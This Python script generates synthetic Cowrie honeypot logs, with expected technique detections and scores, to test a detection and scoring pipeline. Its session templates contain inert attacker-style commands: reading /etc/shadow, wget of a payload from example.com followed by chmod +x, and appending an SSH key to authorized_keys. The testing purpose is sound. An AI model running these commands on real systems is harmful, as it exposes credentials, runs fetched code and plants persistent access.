"""Make synthetic Cowrie sessions in the raw log format. Usage: scripts/README.md.

Writes, to a local folder only (no AWS, standard library only):
    raw/<sensor>/<day>/<HHMMSS>-SYNxxxxx.jsonl.gz   data contract section 3
    messages/000001.json ...                        S3 event messages, send order
    manifest.json                                   expected results per case

Everything comes from the fixed templates below, never from real logs: source
IPs are documentation addresses, URLs are on example.com, and the "commands"
are inert strings that nothing here runs. The same --seed and --start give the
same files.
"""

from __future__ import annotations

import argparse
import hashlib
import importlib.util
import ipaddress
import json
import random
import re
import string
import sys
import tempfile
from collections import Counter
from datetime import UTC, datetime, timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import rawlog

DEFAULT_OUT = Path(__file__).resolve().parent / "out" / "synthetic"
SENSOR_IP = "192.0.2.1"  # stands in for the sensor's own address
SITE = "http://example.com/synthetic"
OVERSIZED_COMMAND = 8000  # past the 4 KB regex cap and the 2,048 stored limit
OVERSIZED_USERNAME = 4000
DOCUMENTATION_NETS = [
    ipaddress.ip_network(net)
    for net in ("192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24")
]
# The sensor named inside an "unverified" event, for each sensor's folder.
OTHER_SENSOR = {"use1": "euw1", "euw1": "aps1", "aps1": "use1"}


def sha(name: str) -> str:
    return hashlib.sha256(f"synthetic:{name}".encode()).hexdigest()


# --- Event templates: (eventid, fields) ---------------------------------------


def preamble(src_port: int = 40000) -> list[tuple[str, dict]]:
    return [
        (
            "cowrie.session.connect",
            {
                "src_port": src_port,
                "dst_ip": SENSOR_IP,
                "dst_port": 2222,
                "protocol": "ssh",
            },
        ),
        ("cowrie.client.version", {"version": "SSH-2.0-SyntheticClient_1.0"}),
        ("cowrie.client.kex", {"hassh": sha("hassh")[:32]}),
    ]


def failed(number: int, username: str = "synthetic-user") -> tuple[str, dict]:
    return (
        "cowrie.login.failed",
        {"username": username, "password": f"synthetic-wrong-{number}"},
    )


def success() -> tuple[str, dict]:
    return (
        "cowrie.login.success",
        {"username": "synthetic-user", "password": "synthetic-pass"},
    )


def cmd(text: str) -> tuple[str, dict]:
    return ("cowrie.command.input", {"input": text})


def closed() -> tuple[str, dict]:
    return ("cowrie.session.closed", {})  # duration_ms is filled in


def light() -> list[tuple[str, dict]]:
    """Login and one harmless discovery command: session score 15 + 2."""
    return [*preamble(), success(), cmd("uname -a"), closed()]


def shell() -> list[tuple[str, dict]]:
    return [
        *preamble(),
        success(),
        ("cowrie.client.size", {"width": 80, "height": 24}),  # "anything else"
        cmd("uname -a"),
        cmd("whoami"),
        cmd("cat /proc/cpuinfo"),
        cmd("echo synthetic-unmatched-marker"),
        cmd("synthetic-nonexistent-command"),
        ("cowrie.command.failed", {"input": "synthetic-nonexistent-command"}),
        ("cowrie.direct-tcpip.request", {"dst_ip": "203.0.113.200", "dst_port": 80}),
        closed(),
    ]


def download() -> list[tuple[str, dict]]:
    return [
        *preamble(),
        success(),
        cmd(f"wget {SITE}/payload.sh -O /tmp/payload.sh"),
        (
            "cowrie.session.file_download",
            {
                "url": f"{SITE}/payload.sh",
                "shasum": sha("payload"),
                "outfile": f"var/lib/cowrie/downloads/{sha('payload')}",
            },
        ),
        cmd(f"wget {SITE}/missing.bin"),
        ("cowrie.session.file_download.failed", {"url": f"{SITE}/missing.bin"}),
        (
            "cowrie.session.file_upload",
            {
                "filename": "synthetic-upload.txt",
                "shasum": sha("upload"),
                "outfile": f"var/lib/cowrie/downloads/{sha('upload')}",
            },
        ),
        cmd("chmod +x /tmp/payload.sh"),
        closed(),
    ]


def heavy() -> list[tuple[str, dict]]:
    """The highest session score, 60: login 15, techniques 25, malware 20."""
    return [
        *preamble(),
        success(),
        cmd("cat /etc/shadow"),
        cmd(f"wget {SITE}/tool.sh"),
        (
            "cowrie.session.file_download",
            {
                "url": f"{SITE}/tool.sh",
                "shasum": sha("tool"),
                "outfile": f"var/lib/cowrie/downloads/{sha('tool')}",
            },
        ),
        cmd("echo ssh-rsa SYNTHETIC-NOT-A-KEY >> ~/.ssh/authorized_keys"),
        cmd("crontab -l"),
        closed(),
    ]


# --- Expected results (checked against the real rules by --self-test) -----------

NOTHING = None  # not gated, so never analysed
LIGHT = (["T1078", "T1082"], {"login": 15, "techniques": 2, "malware": 0})
SHELL = (["T1033", "T1078", "T1082"], {"login": 15, "techniques": 4, "malware": 0})
BRUTE = (["T1078", "T1110.001"], {"login": 15, "techniques": 2, "malware": 0})
DOWNLOAD = (
    ["T1078", "T1105", "T1222.002"],
    {"login": 15, "techniques": 15, "malware": 20},
)
HEAVY = (
    ["T1003.008", "T1053.003", "T1078", "T1098.004", "T1105"],
    {"login": 15, "techniques": 25, "malware": 20},
)


class Builder:
    """Collects sessions and files; one seeded random source for all of it."""

    def __init__(self, seed: int, start: datetime):
        self.start = start
        self.rng = random.Random(f"{seed}|{start.isoformat()}")
        self.files: list[dict] = []  # in send order
        self.sessions: list[dict] = []
        self.attackers: list[dict] = []

    def session(
        self,
        case: str,
        sensor: str,
        ip: str,
        steps: list[tuple[str, dict]],
        expected,
        minute: float,
        begin: datetime | None = None,
        step: float | None = None,
        claimed: str | None = None,
    ) -> list[tuple[datetime, str]]:
        """One session's (time, Cowrie line) pairs, and its expected result."""
        session_id = f"{self.rng.getrandbits(48):012x}"
        moment = first = begin or self.start + timedelta(minutes=minute)
        lines = []
        for eventid, fields in steps:
            if eventid == "cowrie.session.closed":
                duration = (moment - first) // timedelta(milliseconds=1)
                fields = {"duration_ms": duration}
            event = {
                "eventid": eventid,
                **fields,
                "session": session_id,
                "src_ip": ip,
                "sensor": claimed or sensor,
                "timestamp": iso(moment),
                "message": f"synthetic {eventid}",
            }
            lines.append((moment, json.dumps(event, separators=(",", ":"))))
            moment += timedelta(
                milliseconds=step * 1000 if step else self.rng.randint(200, 1500)
            )
        eventids = [eventid for eventid, _ in steps]
        has_closed = "cowrie.session.closed" in eventids
        techniques, breakdown = expected or ([], None)
        self.sessions.append(
            {
                "case": case,
                "session_id": f"{sensor}-{session_id}",
                "sensor": sensor,
                "src_ip": ip,
                "verified": claimed is None,
                "login_success": "cowrie.login.success" in eventids,
                "gated": expected is not NOTHING,
                "status": "closed" if has_closed else "swept",
                "closed_at": iso(lines[-1][0]) if has_closed else None,
                "events": dict(sorted(Counter(eventids).items())),
                "techniques": techniques,
                "session_score": sum(breakdown.values()) if breakdown else None,
                "score_breakdown": breakdown,
            }
        )
        return lines

    def file(
        self,
        case: str,
        sensor: str,
        lines: list[tuple[datetime, str]],
        malformed: int = 0,
    ) -> None:
        """One object. Its key takes the time of the first line, as Fluent Bit's does."""
        alphabet = string.ascii_letters + string.digits
        uuid = rawlog.SYNTHETIC_MARK + "".join(self.rng.choices(alphabet, k=5))
        self.files.append(
            {
                "key": rawlog.build_key(sensor, lines[0][0], uuid),
                "case": case,
                "lines": len(lines),
                "malformed_lines": malformed,
                "body": rawlog.pack([line for _, line in lines]),
            }
        )

    def attacker(
        self,
        case: str,
        ip: str,
        sensors: list[str],
        score: int | None,
        blocked: bool = False,
        alert: bool = False,
    ) -> None:
        self.attackers.append(
            {
                "case": case,
                "src_ip": ip,
                "sensors_seen": sorted(sensors),
                "attacker_score": score,
                "blocked": blocked,
                "alert_requested": alert,
            }
        )


# --- The cases ----------------------------------------------------------------


def basic(b: Builder, wanted: set[str]) -> None:
    """Per sensor: a scan, a failed brute force and a shell, in one mixed file."""
    kinds = [
        (
            "scan",
            lambda: [*preamble()[:2], closed()],
            NOTHING,
            10,
            None,
        ),
        (
            "bruteforce_failed",
            lambda: [*preamble(), *[failed(n) for n in range(6)], closed()],
            NOTHING,
            20,
            None,
        ),
        ("shell", shell, SHELL, 30, 19),
    ]
    for index, sensor in enumerate(rawlog.SENSORS, 1):
        lines = []
        for case, steps, expected, host, score in kinds:
            if case not in wanted:
                continue
            ip = f"192.0.2.{host + index}"
            lines += b.session(case, sensor, ip, steps(), expected, index)
            b.attacker(case, ip, [sensor], score)
        if lines:
            b.file("basic", sensor, sorted(lines, key=lambda pair: pair[0]))


def bruteforce_success(b: Builder) -> None:
    steps = [*preamble(), *[failed(n) for n in range(5)], success(), closed()]
    ip = "198.51.100.41"
    b.file(
        "bruteforce_success",
        "use1",
        b.session("bruteforce_success", "use1", ip, steps, BRUTE, 5),
    )
    b.attacker("bruteforce_success", ip, ["use1"], 17)


def download_case(b: Builder) -> None:
    ip = "198.51.100.42"
    b.file(
        "download", "euw1", b.session("download", "euw1", ip, download(), DOWNLOAD, 7)
    )
    b.attacker("download", ip, ["euw1"], 50)


def high_risk(b: Builder) -> None:
    """One IP on all three sensors: 60 + reputation 0 + multi-sensor 10 = 70."""
    ip = "198.51.100.50"
    for sensor, steps, expected, minute in (
        ("use1", light, LIGHT, 9),
        ("aps1", light, LIGHT, 11),
        ("euw1", heavy, HEAVY, 13),
    ):
        b.file(
            "high_risk",
            sensor,
            b.session("high_risk", sensor, ip, steps(), expected, minute),
        )
    b.attacker("high_risk", ip, list(rawlog.SENSORS), 70, blocked=True, alert=True)


def unverified(b: Builder) -> None:
    """The same attack with every event naming another sensor: never blocked."""
    ip = "198.51.100.60"
    for sensor, steps, expected, minute in (
        ("use1", light, LIGHT, 15),
        ("euw1", light, LIGHT, 17),
        ("aps1", heavy, HEAVY, 19),
    ):
        lines = b.session(
            "unverified",
            sensor,
            ip,
            steps(),
            expected,
            minute,
            claimed=OTHER_SENSOR[sensor],
        )
        b.file("unverified", sensor, lines)
    b.attacker("unverified", ip, list(rawlog.SENSORS), 70, blocked=False, alert=True)


def malformed(b: Builder) -> None:
    ip = "203.0.113.71"
    lines = b.session("malformed", "aps1", ip, light(), LIGHT, 21)
    when = lines[3][0]
    lines[4:4] = [
        (when, '{"eventid":"cowrie.command.input","input":"synthetic cut off'),
        (when, '["synthetic","valid","JSON","but","not","an","object"]'),
    ]
    b.file("malformed", "aps1", lines, malformed=2)
    b.attacker("malformed", ip, ["aps1"], 17)


def oversized(b: Builder) -> None:
    ip = "203.0.113.72"
    steps = [
        *preamble(),
        failed(0, "u" * OVERSIZED_USERNAME),
        success(),
        cmd("uname -a " + "A" * OVERSIZED_COMMAND),
        closed(),
    ]
    b.file(
        "oversized",
        "use1",
        b.session("oversized", "use1", ip, steps, LIGHT, 23),
    )
    b.attacker("oversized", ip, ["use1"], 17)


def duplicate(b: Builder) -> None:
    """The same lines in two objects (a retried upload): nothing may double."""
    ip = "203.0.113.73"
    lines = b.session("duplicate", "euw1", ip, light(), LIGHT, 25)
    b.file("duplicate", "euw1", lines)
    b.file("duplicate", "euw1", lines)
    b.attacker("duplicate", ip, ["euw1"], 17)


def out_of_order(b: Builder) -> None:
    """`closed` arrives first, alone; the rest of the session comes after it."""
    ip = "203.0.113.74"
    lines = b.session("out_of_order", "aps1", ip, light(), LIGHT, 27)
    b.file("out_of_order", "aps1", lines[-1:])
    b.file("out_of_order", "aps1", lines[:-1])
    b.attacker("out_of_order", ip, ["aps1"], 17)


def midnight(b: Builder) -> None:
    """Starts 20 s before the last midnight: the key has the earlier day."""
    ip = "203.0.113.75"
    last_midnight = b.start.replace(hour=0, minute=0, second=0, microsecond=0)
    lines = b.session(
        "midnight",
        "use1",
        ip,
        light(),
        LIGHT,
        0,
        begin=last_midnight - timedelta(seconds=20),
        step=7,
    )
    b.file("midnight", "use1", lines)
    b.attacker("midnight", ip, ["use1"], 17)


def no_closed(b: Builder) -> None:
    """No `closed` event: the 30-minute sweeper closes it, then the gate runs."""
    ip = "203.0.113.76"
    lines = b.session("no_closed", "euw1", ip, light()[:-1], LIGHT, 29)
    b.file("no_closed", "euw1", lines)
    b.attacker("no_closed", ip, ["euw1"], 17)


BASIC_CASES = ("scan", "bruteforce_failed", "shell")
OTHER_CASES = {
    "bruteforce_success": bruteforce_success,
    "download": download_case,
    "high_risk": high_risk,
    "unverified": unverified,
    "malformed": malformed,
    "oversized": oversized,
    "duplicate": duplicate,
    "out_of_order": out_of_order,
    "midnight": midnight,
    "no_closed": no_closed,
}
CASES = (*BASIC_CASES, *OTHER_CASES)


def build(seed: int, start: datetime, cases: list[str]) -> Builder:
    builder = Builder(seed, start)
    basic(builder, set(cases))
    for name, make in OTHER_CASES.items():
        if name in cases:
            make(builder)
    return builder


# --- Writing ------------------------------------------------------------------


def clear_previous(out: Path) -> None:
    """Remove an earlier run's files (only the ones its manifest lists)."""
    if not out.exists() or not any(out.iterdir()):
        return
    manifest = out / "manifest.json"
    if not manifest.is_file():
        raise SystemExit(f"{out} isn't empty and isn't an earlier run's folder.")
    previous = json.loads(manifest.read_text(encoding="utf-8"))
    for number, entry in enumerate(previous.get("files", []), 1):
        if rawlog.is_synthetic_key(entry["key"]):
            (out / entry["key"]).unlink(missing_ok=True)
        (out / "messages" / f"{number:06d}.json").unlink(missing_ok=True)
    manifest.unlink()


def write(builder: Builder, out: Path, seed: int, bucket: str) -> dict:
    clear_previous(out)
    messages = out / "messages"
    messages.mkdir(parents=True, exist_ok=True)
    files = []
    for number, entry in enumerate(builder.files, 1):
        path = out / entry["key"]
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(entry["body"])
        size = len(entry["body"])
        message = rawlog.s3_event_message(bucket, entry["key"], size, builder.start)
        (messages / f"{number:06d}.json").write_text(message + "\n", encoding="utf-8")
        files.append({k: v for k, v in entry.items() if k != "body"} | {"size": size})
    manifest = {
        "schema_version": 1,
        "synthetic": True,
        "seed": seed,
        "start": iso(builder.start),
        "assumptions": [
            "Reputation is 0: hp-reputation calls documentation IPs 'not a public IP'.",
            "Attacker scores are the final ones, once every session of the IP is scored.",
            "No source IP is on the team allowlist.",
        ],
        "totals": {
            "files": len(files),
            "lines": sum(f["lines"] for f in files),
            "malformed_lines": sum(f["malformed_lines"] for f in files),
            "sessions": len(builder.sessions),
            "gated_sessions": sum(s["gated"] for s in builder.sessions),
        },
        "files": files,  # in send order
        "sessions": builder.sessions,
        "attackers": builder.attackers,
    }
    (out / "manifest.json").write_text(
        json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
    )
    return manifest


def iso(moment: datetime) -> str:
    return moment.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def default_start() -> datetime:
    """Two hours ago: in the past, inside the scorer's 7 days, past the sweeper's 30 min."""
    return (datetime.now(UTC) - timedelta(hours=2)).replace(second=0, microsecond=0)


def parse_start(text: str) -> datetime:
    moment = datetime.fromisoformat(text)
    if moment.tzinfo is None:
        raise argparse.ArgumentTypeError("give a time zone, e.g. 2026-12-06T10:00:00Z")
    return moment.astimezone(UTC)


# --- Self-test ----------------------------------------------------------------


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module  # dataclasses look their module up here
    spec.loader.exec_module(module)
    return module


def self_test() -> None:
    """Offline. Checks the format, and the expected scores with the real code."""
    sys.dont_write_bytecode = True
    services = Path(__file__).resolve().parent.parent / "services"
    rules = load("hp_selftest_rules", services / "attack-rules" / "rules.py")
    scoring = load("hp_selftest_scoring", services / "scorer" / "scoring.py")
    start = datetime(2026, 12, 6, 10, 0, tzinfo=UTC)

    with tempfile.TemporaryDirectory() as temp:
        out = Path(temp) / "a"
        manifest = write(build(7, start, list(CASES)), out, 7, "bucket")
        again = Path(temp) / "b"
        write(build(7, start, list(CASES)), again, 7, "bucket")
        for path in sorted(p for p in out.rglob("*") if p.is_file()):
            assert path.read_bytes() == (again / path.relative_to(out)).read_bytes()
        other = write(build(8, start, list(CASES)), again, 8, "bucket")
        assert (
            other["sessions"][0]["session_id"] != manifest["sessions"][0]["session_id"]
        )
        assert len(list(again.rglob("*.jsonl.gz"))) == len(other["files"])

        events: dict[str, dict] = {}  # session_id -> {raw line: event}
        for entry in manifest["files"]:
            parts = rawlog.parse_key(entry["key"])
            assert parts and rawlog.is_synthetic_key(entry["key"])
            lines = rawlog.unpack((out / entry["key"]).read_bytes())
            assert len(lines) == entry["lines"]
            first = json.loads(lines[0])["timestamp"]
            assert first[:10] == parts["day"]
            assert first[11:19].replace(":", "") == parts["time"]
            bad = 0
            for line in lines:
                assert len(line) < 32 * 1024  # far below Fluent Bit's 64 KB
                try:
                    event = json.loads(line)
                except ValueError:
                    bad += 1
                    continue
                if not isinstance(event, dict):
                    bad += 1
                    continue
                for field in ("src_ip", "dst_ip"):
                    if field in event:
                        address = ipaddress.ip_address(event[field])
                        assert any(address in net for net in DOCUMENTATION_NETS)
                for host in re.findall(r"://([^/\s\"]+)", line):
                    assert host == "example.com"
                session_id = f"{parts['sensor']}-{event['session']}"
                events.setdefault(session_id, {})[line] = event
            assert bad == entry["malformed_lines"]

    assert set(events) == {s["session_id"] for s in manifest["sessions"]}
    by_ip: dict[str, list[dict]] = {}
    for expected in manifest["sessions"]:
        found = list(events[expected["session_id"]].values())
        counts = Counter(e["eventid"] for e in found)
        assert dict(sorted(counts.items())) == expected["events"]
        assert all(
            (e["sensor"] == expected["sensor"]) == expected["verified"] for e in found
        )
        login = "cowrie.login.success" in counts
        gated = login or counts["cowrie.command.input"] > 0
        assert (login, gated) == (expected["login_success"], expected["gated"])
        by_ip.setdefault(expected["src_ip"], []).append(expected)
        if not gated:
            continue
        stored = [  # as the parser stores them: strings cut to 2,048
            {
                "eventid": e["eventid"],
                "ts": e["timestamp"],
                "data": {k: v[:2048] for k, v in e.items() if isinstance(v, str)},
            }
            for e in found
        ]
        result = rules.analyse(stored)
        assert sorted(t["id"] for t in result["techniques"]) == expected["techniques"]
        score, breakdown = scoring.session_score(
            {
                "login_success": login,
                "downloads_count": counts["cowrie.session.file_download"],
                "uploads_count": counts["cowrie.session.file_upload"],
            },
            result["techniques"],
            result["technique_points"],
        )
        assert (score, breakdown) == (
            expected["session_score"],
            expected["score_breakdown"],
        ), expected["case"]

    assert {a["src_ip"] for a in manifest["attackers"]} == set(by_ip)
    for attacker in manifest["attackers"]:
        sessions = by_ip[attacker["src_ip"]]
        sensors = {s["sensor"] for s in sessions}
        assert sorted(sensors) == attacker["sensors_seen"]
        if not any(s["gated"] for s in sessions):
            assert attacker["attacker_score"] is None
            continue
        worst = max(s["session_score"] or 0 for s in sessions)
        score, _ = scoring.attacker_score(worst, None, sensors)
        assert score == attacker["attacker_score"], attacker["case"]
        high = score >= 70
        assert attacker["alert_requested"] == high
        assert attacker["blocked"] == (high and all(s["verified"] for s in sessions))

    midnight_file = next(f for f in manifest["files"] if f["case"] == "midnight")
    assert rawlog.parse_key(midnight_file["key"])["day"] == "2026-12-05"
    last = next(s for s in manifest["sessions"] if s["case"] == "midnight")
    assert last["closed_at"].startswith("2026-12-06")
    first, second = [f["key"] for f in manifest["files"] if f["case"] == "out_of_order"]
    assert rawlog.parse_key(first)["time"] >= rawlog.parse_key(second)["time"]
    print(f"synthetic_attack.py self-test: OK ({manifest['totals']})")


# --- Command line -------------------------------------------------------------


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Write synthetic attack logs to a local folder (scripts/README.md)."
    )
    parser.add_argument(
        "--seed", type=int, default=1, help="a new seed, new session IDs"
    )
    parser.add_argument(
        "--start",
        type=parse_start,
        help="first session's time, e.g. 2026-12-06T10:00:00Z (default: 2 h ago)",
    )
    parser.add_argument("--out", type=Path, default=DEFAULT_OUT)
    parser.add_argument(
        "--cases", help="comma-separated; default all: " + ", ".join(CASES)
    )
    parser.add_argument(
        "--bucket", default="hp-raw-logs-local", help="bucket name in the messages"
    )
    parser.add_argument("--self-test", action="store_true")
    args = parser.parse_args(argv)
    if args.self_test:
        self_test()
        return 0
    cases = args.cases.split(",") if args.cases else list(CASES)
    unknown = sorted(set(cases) - set(CASES))
    if unknown:
        parser.error(f"unknown cases: {', '.join(unknown)}")
    start = args.start or default_start()
    age = datetime.now(UTC) - start
    if not timedelta(hours=1) <= age <= timedelta(days=5):
        print(
            "Warning: --start isn't between 1 hour and 5 days ago, so the live"
            " scorer or sweeper may not give the manifest's results.",
            file=sys.stderr,
        )
    manifest = write(build(args.seed, start, cases), args.out, args.seed, args.bucket)
    print(f"Wrote to {args.out} (seed {args.seed}, start {iso(start)}):")
    for key, value in manifest["totals"].items():
        print(f"  {key}: {value}")
    for case in cases:
        count = sum(s["case"] == case for s in manifest["sessions"])
        print(f"  case {case}: {count} sessions")
    return 0


if __name__ == "__main__":
    sys.exit(main())
